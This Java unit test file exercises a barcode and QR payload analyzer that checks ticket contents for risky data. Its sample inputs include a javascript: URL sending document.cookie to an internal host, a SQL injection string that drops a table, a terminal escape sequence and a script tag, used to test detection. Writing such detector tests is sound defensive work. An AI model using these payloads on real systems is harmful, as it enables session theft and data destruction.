package io.github.juninatt.barcodebouncer.analysis;

import static io.github.juninatt.barcodebouncer.FindingAssertions.assertHas;
import static io.github.juninatt.barcodebouncer.FindingAssertions.assertLacks;
import static io.github.juninatt.barcodebouncer.FindingAssertions.assertNothingAbove;
import static io.github.juninatt.barcodebouncer.ticket.SyntheticTickets.record;
import static io.github.juninatt.barcodebouncer.ticket.SyntheticTickets.ticket;
import static org.junit.jupiter.api.Assertions.assertEquals;

import io.github.juninatt.barcodebouncer.model.Finding;
import io.github.juninatt.barcodebouncer.model.Payload;
import io.github.juninatt.barcodebouncer.model.Severity;
import java.nio.charset.StandardCharsets;
import java.util.List;
import org.junit.jupiter.api.Test;

class PayloadAnalyzerTest {

  private final PayloadAnalyzer analyzer = new PayloadAnalyzer();

  private List<Finding> analyzeText(String text) {
    return analyzer.analyze(new Payload("QR_CODE", text, text.getBytes(StandardCharsets.UTF_8)));
  }

  private List<Finding> analyzeBytes(byte[] bytes) {
    return analyzer.analyze(
        new Payload("AZTEC", new String(bytes, StandardCharsets.ISO_8859_1), bytes));
  }

  @Test
  void plainTextIsClean() {
    assertNothingAbove(
        analyzeText("Stockholm C - G\u00F6teborg C, dep 08:05, coach 3"), Severity.INFO);
  }

  @Test
  void runsSchemeAndContentChecks() {
    List<Finding> f = analyzeText("javascript:fetch('http://10.0.0.1/'+document.cookie)");
    assertHas(f, "scheme.script", Severity.HIGH);
    assertHas(f, "url.internal", Severity.HIGH);
  }

  @Test
  void sortsMostSevereFirst() {
    List<Finding> f = analyzeText("https://8.8.8.8/?a=<script>");
    assertEquals(Severity.HIGH, f.getFirst().severity());
    assertEquals(Severity.INFO, f.getLast().severity());
  }

  @Test
  void shortTextWithEscapeIsStillTreatedAsText() {
    assertHas(analyzeText("ok\u001B]0;x\u0007"), "ctrl.ansi", Severity.HIGH);
  }

  @Test
  void binaryPayloadSkipsTextChecks() {
    byte[] b = new byte[64];
    for (int i = 0; i < b.length; i++) {
      b[i] = (byte) i;
    }
    List<Finding> f = analyzeBytes(b);
    assertHas(f, "encoding.binary", Severity.INFO);
    assertLacks(f, "ctrl.");
  }

  @Test
  void notesNonUtf8Text() {
    byte[] latin1 = "G\u00F6teborg".getBytes(StandardCharsets.ISO_8859_1);
    assertHas(analyzeBytes(latin1), "encoding.not-utf8", Severity.INFO);
  }

  @Test
  void inspectsTicketAndItsFreeTextFields() {
    byte[] t = ticket(record("U_TLAY", "Name: Robert'); DROP TABLE tickets;--"));
    List<Finding> f = analyzeBytes(t);
    assertHas(f, "uic.detected", Severity.INFO);
    assertHas(f, "uic.inject.sql", Severity.HIGH);
  }

  @Test
  void brokenTicketIsReportedWithoutRecordChecks() {
    List<Finding> f = analyzeBytes("#UT01".getBytes(StandardCharsets.US_ASCII));
    assertHas(f, "uic.truncated", Severity.MEDIUM);
    assertEquals(1, f.size());
  }

  @Test
  void flagsLongPayload() {
    assertHas(analyzeText("a".repeat(5_000)), "size.long", Severity.LOW);
  }

  @Test
  void truncatesHugePayload() {
    List<Finding> f = analyzeText("a".repeat(200_000) + "<script>");
    assertHas(f, "size.truncated", Severity.MEDIUM);
    assertLacks(f, "inject.html");
  }
}
